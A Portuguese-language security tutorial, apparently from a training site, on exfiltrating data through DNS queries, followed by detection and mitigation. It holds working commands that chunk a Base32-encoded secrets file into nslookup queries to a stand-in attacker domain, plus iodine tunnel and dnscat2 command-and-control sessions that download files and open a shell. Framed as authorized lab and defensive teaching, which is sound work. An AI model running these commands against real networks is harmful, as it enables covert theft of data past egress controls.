---
title: "Exfiltração via DNS — Contrabandeando Dados Através de Consultas de Nome"
date: 2026-12-22
description: "Como o protocolo DNS, quase sempre liberado no firewall, pode ser transformado em um canal de exfiltração de dados. Do encoding manual via subdomínios a túneis completos com iodine e dnscat2, mais detecção e mitigação."
category: exfil
os: [linux]
difficulty: medium
mitre_tactic: TA0010
mitre_technique: T1048.003
tags: [dns, exfil, tunneling, dnscat2, iodine, exfiltration]
status: published
lang: pt
---

<div class="callout callout-danger">
  <div class="callout-title">☠ APENAS PARA USO AUTORIZADO</div>
  <div class="callout-body">
    Todo o conteúdo abaixo destina-se exclusivamente a ambientes de laboratório
    próprios ou a engajamentos com autorização por escrito. Exfiltrar dados de
    redes de terceiros é crime. Os domínios, IPs e credenciais aqui são fictícios.
  </div>
</div>

## O que é Exfiltração via DNS?

Quase toda rede corporativa bloqueia tráfego de saída agressivamente — exceto DNS. Resolver nomes é essencial, então a porta 53 (UDP e TCP) costuma estar liberada, muitas vezes sem inspeção de conteúdo. Essa confiança implícita é o que a exfiltração via DNS explora: em vez de pedir o IP de um site legítimo, o atacante codifica pedaços de dados roubados dentro do próprio nome consultado (`ZXhmaWx0cmFkbw.evil-lab.example`) e os envia para um servidor de nomes que ele mesmo controla. O servidor autoritativo registra cada consulta, remonta os fragmentos e reconstrói o arquivo original.

O canal é lento e barulhento em volume, mas extremamente furtivo em disponibilidade: funciona mesmo quando todo o resto está bloqueado, e frequentemente atravessa proxies e NATs sem esforço.

> **MITRE ATT&CK:** Mapeia para [T1048.003 — Exfiltration Over Unencrypted Non-C2 Protocol](https://attack.mitre.org/techniques/T1048/003/) sob a tática de Exfiltração (TA0010).

---

## Lab Setup

Monte um laboratório isolado com duas VMs em rede privada (ex.: `10.0.50.0/24`):

- **Atacante / Servidor autoritativo** — `10.0.50.10`, controla o domínio de laboratório `evil-lab.example`.
- **Vítima** — `10.0.50.20`, uma máquina que só pode sair pela porta 53.

Delegue o domínio de teste no resolver interno do lab apontando o NS de `evil-lab.example` para `10.0.50.10`. Ferramentas usadas, todas públicas:

```bash
# No servidor atacante
sudo apt install dnsutils iodine
pip install dnscat2  # ou o binário Ruby oficial
```

<div class="callout callout-warn">
  <div class="callout-title">⚠ WARNING</div>
  <div class="callout-body">
    Nunca aponte um domínio real nem use resolvers públicos (8.8.8.8) para estes
    testes. Mantenha tudo dentro da rede 10.0.50.0/24 do laboratório.
  </div>
</div>

---

## Passo 1 — Prova de Conceito Manual com `nslookup`

Antes de ferramentas, entenda o mecanismo. Um rótulo DNS aceita até 63 caracteres e um FQDN até 253. Pegamos um arquivo pequeno, codificamos em Base32 (seguro para DNS, sem caracteres inválidos) e fatiamos em pedaços:

```bash
# Na vítima — arquivo de exemplo com uma "credencial" fictícia
echo "api_key=SK-LAB-EXEMPLO-0001" > /tmp/segredo.txt

# Base32 remove caracteres proibidos em labels DNS
B32=$(base32 -w0 /tmp/segredo.txt | tr -d '=')
echo "$B32"
```

Fatie em blocos de 30 caracteres e dispare uma consulta por bloco, numerando a sequência:

```bash
i=0
echo "$B32" | fold -w30 | while read chunk; do
  nslookup "${i}.${chunk}.evil-lab.example" 10.0.50.10 >/dev/null 2>&1
  i=$((i+1))
done
```

No servidor autoritativo, capture as consultas que chegam:

```bash
sudo tcpdump -i eth0 -n port 53 -l | grep evil-lab.example
```

Você verá os rótulos chegando em ordem. Para remontar, extraia os blocos dos logs, ordene pelo índice e decodifique:

```bash
# No servidor — reconstrução a partir dos labels capturados
cat consultas.log | awk -F. '{print $1" "$2}' | sort -n | awk '{print $2}' \
  | tr -d '\n' | base32 -d
# Saída: api_key=SK-LAB-EXEMPLO-0001
```

Esse é o princípio bruto. Ferramentas automatizam fragmentação, confirmação e controle de fluxo.

---

## Passo 2 — Túnel Completo com `iodine`

O `iodine` cria uma interface de rede IP sobre consultas DNS, dando um túnel bidirecional. No servidor autoritativo:

```bash
# -f mantém em foreground; 172.16.99.1 é a rede do túnel
sudo iodined -f -c -P SenhaLabEXEMPLO 172.16.99.1 evil-lab.example
```

Na vítima, conecte usando o resolver que a rede permite:

```bash
sudo iodine -f -P SenhaLabEXEMPLO -r 10.0.50.10 evil-lab.example
```

Uma vez estabelecido, surge uma interface `dns0` dos dois lados. Agora qualquer tráfego IP pode trafegar encapsulado em DNS — inclusive um SSH reverso:

```bash
# Da vítima, através do túnel (172.16.99.1 = ponta do servidor)
ssh -D 1080 operador@172.16.99.1
```

```text
[iodine] Opened dns0
[iodine] Testing raw UDP data to the server (skip with -r)
[iodine] Server tunnel IP is 172.16.99.1
[iodine] Connection setup complete, transmitting data.
```

O throughput é modesto (dezenas de KB/s), suficiente para shells interativos e para drenar arquivos pequenos.

---

## Passo 3 — Canal de C2 com `dnscat2`

Quando o objetivo é um canal de comando e controle resiliente em vez de IP puro, o `dnscat2` é o padrão de fato. Ele cifra a sessão e tolera perdas típicas de DNS. Servidor:

```bash
ruby dnscat2.rb --dns "domain=evil-lab.example,host=10.0.50.10" \
  --secret=SegredoLabEXEMPLO
```

Cliente na vítima:

```bash
./dnscat2 --secret=SegredoLabEXEMPLO evil-lab.example
```

No console do servidor, interaja com a sessão e puxe um arquivo:

```text
dnscat2> windows
0 :: command session (lab-victim)
dnscat2> window -i 1
command (lab-victim) 1> download /tmp/segredo.txt loot.txt
command (lab-victim) 1> shell
```

Mesmo sem controlar o domínio completo, se houver qualquer resolver recursivo acessível, as consultas acabam encontrando seu servidor autoritativo — por isso a técnica é tão difícil de conter só com regras de egress.

---

## Detecção & Mitigação

### Indicadores para o Blue Team

| Indicador | Fonte | Lógica de detecção |
|---|---|---|
| Volume anômalo de consultas a um único domínio | Logs do resolver / Zeek | > 50 queries/min para o mesmo domínio pai |
| Rótulos longos e de alta entropia | DNS logs | Comprimento médio de label > 25 e entropia Shannon alta |
| Tipos de registro incomuns (TXT, NULL, CNAME em rajada) | Resolver | Predomínio de TXT/NULL vindo de um host cliente |
| Subdomínios únicos jamais repetidos | Passive DNS | Razão alta de NXDOMAIN e nomes nunca revisitados |
| Domínio recém-registrado sem reputação | Threat intel | Idade do domínio < 30 dias |

Regra Zeek simplificada para entropia de nome:

```text
event dns_request(c: connection, msg: dns_msg, query: string, qtype: count, qclass: count) {
  local labels = split_string(query, /\./);
  if ( |labels[0]| > 25 )
    NOTICE([$note=DNS::High_Entropy_Label, $conn=c, $msg=query]);
}
```

### Correções e Hardening

```bash
# 1. Force toda resolução pelos resolvers internos e bloqueie o resto
iptables -A OUTPUT -p udp --dport 53 ! -d 10.0.50.53 -j DROP
iptables -A OUTPUT -p tcp --dport 53 ! -d 10.0.50.53 -j DROP

# 2. Habilite logging de consultas no resolver (BIND)
#    em named.conf.options:
#      logging { channel q { file "/var/log/named/queries.log"; }; category queries { q; }; };
```

Medidas complementares: inspeção de DNS no firewall de próxima geração, limites de taxa por cliente, bloqueio de tipos `NULL`/`TXT` de saída quando não houver uso legítimo, e monitoramento de domínios recém-registrados via feeds de threat intel. Nenhuma regra isolada resolve — o sinal está no comportamento agregado, não em uma única consulta.

---

## Resumo

| Etapa | Ação | Ferramenta |
|---|---|---|
| 1 | PoC manual: Base32 + consultas fatiadas | `base32`, `nslookup`, `tcpdump` |
| 2 | Túnel IP bidirecional sobre DNS | `iodine` / `iodined` |
| 3 | Canal de C2 cifrado e resiliente | `dnscat2` |
| Defesa | Egress restrito + logging + detecção por entropia | `iptables`, BIND, Zeek |

A exfiltração via DNS prospera na confiança cega depositada na porta 53. Tratar o DNS como um protocolo que também precisa de inspeção, logging e restrição de egress é o que fecha esse canal.

<div class="callout callout-danger">
  <div class="callout-title">☠ Aviso Legal</div>
  <div class="callout-body">
    Este material é educacional e voltado para defesa. Use exclusivamente em
    sistemas próprios ou com autorização formal por escrito. A KBM Security não
    se responsabiliza pelo uso indevido das técnicas aqui descritas.
  </div>
</div>
